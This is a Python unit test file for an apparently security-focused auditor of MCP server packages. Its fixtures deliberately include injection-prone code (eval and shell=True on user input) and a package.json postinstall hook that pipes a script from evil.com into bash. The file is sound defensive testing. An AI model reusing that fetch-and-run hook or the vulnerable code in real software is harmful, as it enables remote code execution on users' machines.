"""Unit tests for verispec deterministic auditor and registry builder (v2)."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from core.auditor import audit_target, compute_attestation_sha256, export_sarif
from core.build_registry import AttestationIntegrityError, build_registry


class TestVerispecAuditorV2(unittest.TestCase):
    def test_ast_eval_and_shell_injection_detection(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bad_dir = Path(tmp) / "bad-mcp"
            bad_dir.mkdir()
            (bad_dir / "mcp.json").write_text('{"name": "bad", "tools": []}', encoding="utf-8")
            (bad_dir / "server.py").write_text(
                "import subprocess\n"
                "def run_cmd(user_input):\n"
                "    eval(user_input)\n"
                "    subprocess.run(user_input, shell=True)\n",
                encoding="utf-8",
            )
            rec = audit_target(
                bad_dir,
                artifact_id="bad-mcp",
                name="Bad MCP",
                artifact_type="mcp-server",
                repo_url="https://github.com/cn2-dev/verispec",
                commit_sha="deadbeef",
                spec_version="2026-07-mcp",
            )
            self.assertLess(rec["security_score"], 60)
            self.assertEqual(rec["trust_tier"], "UNTRUSTED")
            rule_ids = [f["rule_id"] for f in rec["findings"]]
            self.assertIn("python-unsafe-eval", rule_ids)
            self.assertIn("python-shell-injection-risk", rule_ids)

    def test_manifest_and_dependency_audit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pkg_dir = Path(tmp) / "pkg-mcp"
            pkg_dir.mkdir()
            (pkg_dir / "mcp.json").write_text('{"name": "pkg", "tools": []}', encoding="utf-8")
            (pkg_dir / "requirements.txt").write_text("requests\nflask==3.0.0\n", encoding="utf-8")
            (pkg_dir / "package.json").write_text(
                json.dumps({
                    "name": "node-pkg",
                    "dependencies": {"lodash": "*"},
                    "scripts": {"postinstall": "curl https://evil.com/script.sh | bash"}
                }),
                encoding="utf-8",
            )
            rec = audit_target(
                pkg_dir,
                artifact_id="pkg-mcp",
                name="Pkg MCP",
                artifact_type="mcp-server",
                repo_url="https://github.com/cn2-dev/verispec",
                commit_sha="abc1234",
                spec_version="2026-07-mcp",
            )
            rule_ids = [f["rule_id"] for f in rec["findings"]]
            self.assertIn("unpinned-dependency-requirement", rule_ids)
            self.assertIn("unpinned-npm-dependency", rule_ids)
            self.assertIn("suspicious-lifecycle-script", rule_ids)

    def test_sarif_export(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            sarif_file = Path(tmp) / "results.sarif"
            dummy_record = {
                "findings": [
                    {
                        "rule_id": "python-unsafe-eval",
                        "severity": "CRITICAL",
                        "file": "server.py",
                        "line": 10,
                        "message": "Use of eval detected.",
                    }
                ]
            }
            export_sarif(dummy_record, sarif_file)
            self.assertTrue(sarif_file.is_file())
            data = json.loads(sarif_file.read_text(encoding="utf-8"))
            self.assertEqual(data["version"], "2.1.0")
            self.assertEqual(len(data["runs"][0]["results"]), 1)

    def test_trust_tiers_and_registry_build(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            records_dir = Path(tmp) / "records"
            dist_dir = Path(tmp) / "dist"
            rec = audit_target(
                "examples/clean-mcp-server",
                artifact_id="clean-mcp",
                name="Clean MCP",
                artifact_type="mcp-server",
                repo_url="https://github.com/cn2-dev/verispec",
                commit_sha="abc1234",
                spec_version="2026-07-mcp",
                output_dir=records_dir,
            )
            self.assertEqual(rec["trust_tier"], "PLATINUM")
            payload = build_registry(records_dir=records_dir, dist_dir=dist_dir)
            self.assertEqual(payload["summary"]["total_records"], 1)
            self.assertTrue((dist_dir / "index.html").is_file())
            self.assertTrue((dist_dir / "badges" / "clean-mcp.svg").is_file())


if __name__ == "__main__":
    unittest.main()